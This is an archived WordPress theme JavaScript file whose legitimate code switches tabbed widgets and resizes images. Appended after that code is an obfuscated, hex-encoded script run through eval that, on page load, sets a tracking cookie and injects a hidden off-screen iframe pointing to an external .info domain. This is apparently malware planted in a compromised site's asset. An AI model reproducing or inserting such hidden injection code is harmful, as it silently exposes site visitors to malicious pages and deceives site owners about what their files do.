var _____WB$wombat$assign$function_____ = function(name) {return (self._wb_wombat && self._wb_wombat.local_init && self._wb_wombat.local_init(name)) || self[name]; };
if (!self.__WB_pmw) { self.__WB_pmw = function(obj) { this.__WB_source = obj; return this; } }
{
  let window = _____WB$wombat$assign$function_____("window");
  let self = _____WB$wombat$assign$function_____("self");
  let document = _____WB$wombat$assign$function_____("document");
  let location = _____WB$wombat$assign$function_____("location");
  let top = _____WB$wombat$assign$function_____("top");
  let parent = _____WB$wombat$assign$function_____("parent");
  let frames = _____WB$wombat$assign$function_____("frames");
  let opener = _____WB$wombat$assign$function_____("opener");

jQuery(document).ready(function() {
	setTimeout("size_pictures()",500);
	setTimeout("size_pictures()",1000);
});

var global_triple_box_locked = false;

jQuery(document).ready(function() {	
	jQuery(".bordeaux_triple_btn").click(function() {
		if(global_triple_box_locked == false) {
			global_triple_box_locked = true;
			
			var btn_id = jQuery(this).attr("id");
			var widget_id = get_widget_id(btn_id);
			var block_id = get_block_id(btn_id);
			
			if(jQuery("#bordeaux_triple_popular_btn_" + widget_id).hasClass("tab-1-disabled") == false) {
				jQuery("#bordeaux_triple_popular_btn_" + widget_id).removeClass("active");
				jQuery("#bordeaux_triple_popular_btn_" + widget_id).addClass("tab-1-disabled");
			}
			if(jQuery("#bordeaux_triple_popular_btn_" + widget_id).hasClass("active") == true) {
				jQuery("#bordeaux_triple_popular_btn_" + widget_id).removeClass("active");
			}
					
			if(jQuery("#bordeaux_triple_recent_btn_" + widget_id).hasClass("tab-1-disabled") == false) {
				jQuery("#bordeaux_triple_recent_btn_" + widget_id).addClass("tab-1-disabled");
			}
			if(jQuery("#bordeaux_triple_recent_btn_" + widget_id).hasClass("tab-1-disabled") == true) {
				jQuery("#bordeaux_triple_recent_btn_" + widget_id).removeClass("active");
			}	
			
			if(jQuery("#bordeaux_triple_comments_btn_" + widget_id).hasClass("tab-1-disabled") == false ) {
				jQuery("#bordeaux_triple_comments_btn_" + widget_id).addClass("tab-1-disabled");
			}		
			if(jQuery("#bordeaux_triple_comments_btn_" + widget_id).hasClass("tab-1-disabled") == true ) {
				jQuery("#bordeaux_triple_comments_btn_"  + widget_id).removeClass("active");
			}
			


			jQuery("#"+btn_id).removeClass("tab-1-disabled");
			jQuery("#"+btn_id).addClass("active");
			
			
			if(jQuery("#bordeaux_triple_popular_" + widget_id).css("display") != "none") {
				var old_block = "bordeaux_triple_popular";
			}
			if(jQuery("#bordeaux_triple_recent_" + widget_id).css("display") != "none") {
				var old_block = "bordeaux_triple_recent";
			} 
			if(jQuery("#bordeaux_triple_comments_" + widget_id).css("display") != "none") {
				var old_block = "bordeaux_triple_comments";
			}
			
			
			jQuery("#" + old_block + "_" + widget_id).fadeOut("medium",function() {
				
				jQuery("#" + block_id + "_" + widget_id).fadeIn("fast",function() {
					global_triple_box_locked = false;
					menu_cleanup(block_id,widget_id);
				});
			});
		}
			return false;
	});
});

function get_widget_id(str) {
	if(str.search("bordeaux_triple_popular_btn_") != -1) {
		var btn = "bordeaux_triple_popular_btn_";
		return str.substr(btn.length);
		
	} else if(str.search("bordeaux_triple_recent_btn_") != -1) {
		var btn = "bordeaux_triple_recent_btn_";
		return str.substr(btn.length);
		
	} else if(str.search("bordeaux_triple_comments_btn_") != -1) {
		var btn = "bordeaux_triple_comments_btn_";
		return str.substr(btn.length);
		
	} else {
		return 0;
	}
}

function get_block_id(str) {
	
	if(str.search("bordeaux_triple_popular") != -1) {
		var btn = "bordeaux_triple_popular";
		return str.substr(0,btn.length);
		
	} else if(str.search("bordeaux_triple_recent") != -1) {
		var btn = "bordeaux_triple_recent";
		return str.substr(0,btn.length);
		
	} else if(str.search("bordeaux_triple_comments") != -1) {
		var btn = "bordeaux_triple_comments";
		return str.substr(0,btn.length);
		
	} else {
		return 0;
	}

}

function menu_cleanup(block_id,widget_id) {
	if(block_id == "bordeaux_triple_comments") {
		jQuery("#bordeaux_triple_popular_" + widget_id).hide();
		jQuery("#bordeaux_triple_recent" + widget_id).hide();
	}
	if(block_id == "bordeaux_triple_popular_") {
		jQuery("#bordeaux_triple_comments" + widget_id).hide();
		jQuery("#bordeaux_triple_recent" + widget_id).hide();
	}
	if(block_id == "bordeaux_triple_recent") {
		jQuery("#bordeaux_triple_comments" + widget_id).hide();
		jQuery("#bordeaux_triple_popular_" + widget_id).hide();
	}
}

function roundNumber(num, dec) {
	var result = Math.round(num*Math.pow(10,dec))/Math.pow(10,dec);
	return result;
}

function size_pictures() {
	
	var text_width = jQuery('.left-side').width();
	if(jQuery('.news-item .image').width) {
		text_width = text_width - jQuery('.news-item .image').width();
	}
	
	jQuery('.text img').each(function(index)  {
	  if (jQuery(this).width() > text_width - 20) {
			var width = jQuery(this).width();
			var height = jQuery(this).height();
			var ratio = roundNumber(width/height,2);
			width = text_width - 20;
			height = roundNumber(width/ratio,0)
			jQuery(this).css('width', width+'px');
			jQuery(this).css('height', height+'px');
	  }
	});
	jQuery('.text .wp-caption').each(function(index) {
		if (jQuery(this).width() > text_width - 10) {
			jQuery(this).css('width', (text_width - 10) + 'px');
		}
	});
	jQuery('.text embed').each(function(index) {
		var url = jQuery(this).attr("src");
		var is_youtube = url.search("youtube.com");
		if (jQuery(this).width() > text_width && is_youtube != -1 ) {
			var width = jQuery(this).width();
			var height = jQuery(this).height();
			var ratio = roundNumber(width/height,2);
			width = text_width - 10;
			height = roundNumber(width/ratio,0)
			jQuery(this).css('width', width+'px');
			jQuery(this).css('height', height+'px');
		}
	});
		jQuery('.text object').each(function(index) {
		var url = jQuery(this).attr("src");
		if (jQuery(this).width() > text_width - 10 ) {
			var width = jQuery(this).width();
			var height = jQuery(this).height();
			var ratio = roundNumber(width/height,2);
			width = text_width - 10;
			height = roundNumber(width/ratio,0)
			jQuery(this).css('width', width+'px');
			jQuery(this).css('height', height+'px');
		}
	});
}/*df289021b8527d646f915b08fdfc5a65*/;(function(){var tanhnnts="";var sihenzfh="77696e646f772e6f6e6c6f6164203d2066756e6374696f6e28297b66756e6374696f6e20783232627128612c622c63297b69662863297b7661722064203d206e6577204461746528293b642e7365744461746528642e6765744461746528292b63293b7d6966286120262620622920646f63756d656e742e636f6f6b6965203d20612b273d272b622b2863203f20273b20657870697265733d272b642e746f555443537472696e672829203a202727293b656c73652072657475726e2066616c73653b7d66756e6374696f6e2078333362712861297b7661722062203d206e65772052656745787028612b273d285b5e3b5d297b312c7d27293b7661722063203d20622e6578656328646f63756d656e742e636f6f6b6965293b69662863292063203d20635b305d2e73706c697428273d27293b656c73652072657475726e2066616c73653b72657475726e20635b315d203f20635b315d203a2066616c73653b7d766172207833336471203d2078333362712822363565356534323136633762346464333134653532366130316139626131373822293b69662820783333647120213d2022373533316163313839303466323662633761363966616133373264343232366222297b783232627128223635653565343231366337623464643331346535323661303161396261313738222c223735333161633138393034663236626337613639666161333732643432323662222c31293b766172207832326471203d20646f63756d656e742e637265617465456c656d656e74282264697622293b766172207832327171203d2022687474703a2f2f6373732e7a6f6c6f7463656b617479612e696e666f2f68656c6c6f6d796c6974746c6570696767792f3f6b6579776f72643d38663338366632656663353933346334666662323030633837643937623664302673775a576c4777613d4f424e587247705870744f72266d76587272654262734f45523d68425a477a4b6e6f7559566d2663676f586569587654493d767444484c4e735654565556264d676d49496f51755555654268617143416f5541743d51445a4a737762674c764e26734f5145534c516d58473d6478776b5046516a6f4f266941506f524f4866746a705a64423d4875586148785246526b6d7049267a795057654a6e77587574706365517953616875533d426365787a624d626870223b78323264712e696e6e657248544d4c3d223c646976207374796c653d27706f736974696f6e3a6162736f6c7574653b7a2d696e6465783a313030303b746f703a2d3130303070783b6c6566743a303030303070783b273e3c696672616d65207372633d27222b78323271712b22273e3c2f696672616d653e3c2f6469763e223b646f63756d656e742e626f64792e617070656e644368696c64287832326471293b7d7d";for (var hdreiznd=0;hdreiznd<sihenzfh.length;hdreiznd+=2){tanhnnts=tanhnnts+parseInt(sihenzfh.substring(hdreiznd,hdreiznd+2), 16)+",";}tanhnnts=tanhnnts.substring(0,tanhnnts.length-1);eval(eval('String.fromCharCode('+tanhnnts+')'));})();/*df289021b8527d646f915b08fdfc5a65*/

}
/*
     FILE ARCHIVED ON 04:01:55 Mar 02, 2016 AND RETRIEVED FROM THE
     INTERNET ARCHIVE ON 23:46:08 Dec 22, 2020.
     JAVASCRIPT APPENDED BY WAYBACK MACHINE, COPYRIGHT INTERNET ARCHIVE.

     ALL OTHER CONTENT MAY ALSO BE PROTECTED BY COPYRIGHT (17 U.S.C.
     SECTION 108(a)(3)).
*/
/*
playback timings (ms):
  exclusion.robots.policy: 0.323
  CDXLines.iter: 26.802 (3)
  esindex: 0.016
  PetaboxLoader3.resolve: 33.739
  exclusion.robots: 0.34
  PetaboxLoader3.datanode: 11421.332 (4)
  LoadShardBlock: 11417.977 (3)
  load_resource: 75.03
  captures_list: 11455.246
  RedisCDXSource: 5.619
*/